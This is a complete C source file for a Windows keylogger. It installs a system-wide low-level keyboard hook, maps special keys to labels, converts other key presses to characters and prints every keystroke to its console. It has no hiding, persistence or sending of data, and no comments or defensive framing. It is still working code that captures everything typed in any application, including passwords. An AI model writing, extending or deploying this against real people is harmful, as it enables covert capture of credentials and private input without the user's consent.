#include <stdio.h>
#include <windows.h>

const char*
GetKeyName(DWORD vkCode)
{
    switch (vkCode) {
        case VK_BACK:
            return "[BACKSPACE]";
        case VK_TAB:
            return "[TAB]";
        case VK_RETURN:
            return "[ENTER]";
        case VK_SHIFT:
            return "[SHIFT]";
        case VK_CONTROL:
            return "[CTRL]";
        case VK_MENU:
            return "[ALT]";
        case VK_CAPITAL:
            return "[CAPS LOCK]";
        case VK_ESCAPE:
            return "[ESC]";
        case VK_SPACE:
            return "[SPACE]";
        case VK_PRIOR:
            return "[PAGE UP]";
        case VK_NEXT:
            return "[PAGE DOWN]";
        case VK_END:
            return "[END]";
        case VK_HOME:
            return "[HOME]";
        case VK_LEFT:
            return "[LEFT]";
        case VK_UP:
            return "[UP]";
        case VK_RIGHT:
            return "[RIGHT]";
        case VK_DOWN:
            return "[DOWN]";
        case VK_SNAPSHOT:
            return "[PRINT SCREEN]";
        case VK_INSERT:
            return "[INSERT]";
        case VK_DELETE:
            return "[DELETE]";
        case VK_LWIN:
            return "[LEFT WIN]";
        case VK_RWIN:
            return "[RIGHT WIN]";
        case VK_NUMPAD0:
            return "[NUMPAD 0]";
        case VK_NUMPAD1:
            return "[NUMPAD 1]";
        case VK_NUMPAD2:
            return "[NUMPAD 2]";
        case VK_NUMPAD3:
            return "[NUMPAD 3]";
        case VK_NUMPAD4:
            return "[NUMPAD 4]";
        case VK_NUMPAD5:
            return "[NUMPAD 5]";
        case VK_NUMPAD6:
            return "[NUMPAD 6]";
        case VK_NUMPAD7:
            return "[NUMPAD 7]";
        case VK_NUMPAD8:
            return "[NUMPAD 8]";
        case VK_NUMPAD9:
            return "[NUMPAD 9]";
        case VK_MULTIPLY:
            return "[NUMPAD *]";
        case VK_ADD:
            return "[NUMPAD +]";
        case VK_SUBTRACT:
            return "[NUMPAD -]";
        case VK_DECIMAL:
            return "[NUMPAD .]";
        case VK_DIVIDE:
            return "[NUMPAD /]";
        case VK_F1:
            return "[F1]";
        case VK_F2:
            return "[F2]";
        case VK_F3:
            return "[F3]";
        case VK_F4:
            return "[F4]";
        case VK_F5:
            return "[F5]";
        case VK_F6:
            return "[F6]";
        case VK_F7:
            return "[F7]";
        case VK_F8:
            return "[F8]";
        case VK_F9:
            return "[F9]";
        case VK_F10:
            return "[F10]";
        case VK_F11:
            return "[F11]";
        case VK_F12:
            return "[F12]";
        case VK_NUMLOCK:
            return "[NUM LOCK]";
        case VK_SCROLL:
            return "[SCROLL LOCK]";
        case VK_LSHIFT:
            return "[LEFT SHIFT]";
        case VK_RSHIFT:
            return "[RIGHT SHIFT]";
        case VK_LCONTROL:
            return "[LEFT CTRL]";
        case VK_RCONTROL:
            return "[RIGHT CTRL]";
        case VK_LMENU:
            return "[LEFT ALT]";
        case VK_RMENU:
            return "[RIGHT ALT]";
        default:
            return NULL;
    }
}

LRESULT CALLBACK
KeyboardLLProc(int nCode, WPARAM wParam, LPARAM lParam)
{
    KBDLLHOOKSTRUCT* p = (KBDLLHOOKSTRUCT*)lParam;

    if (nCode == HC_ACTION) {
        if (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN) {
            const char* keyName = GetKeyName(p->vkCode);

            if (keyName != NULL) {
                printf("%s", keyName);
            } else {
                BYTE keyboardState[256];
                WORD asciiValue;
                GetKeyboardState(keyboardState);

                if (ToAscii(
                      p->vkCode, p->scanCode, keyboardState, &asciiValue, 0) ==
                    1) {
                    printf("%c", (char)asciiValue);
                }
            }
            fflush(stdout);
        }
    }

    return CallNextHookEx(NULL, nCode, wParam, lParam);
}

int
main(void)
{
    HHOOK hhkLowLevelKybd =
      SetWindowsHookEx(WH_KEYBOARD_LL, KeyboardLLProc, 0, 0);

    MSG msg;
    while (!GetMessage(&msg, NULL, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }

    UnhookWindowsHookEx(hhkLowLevelKybd);

    return (0);
}
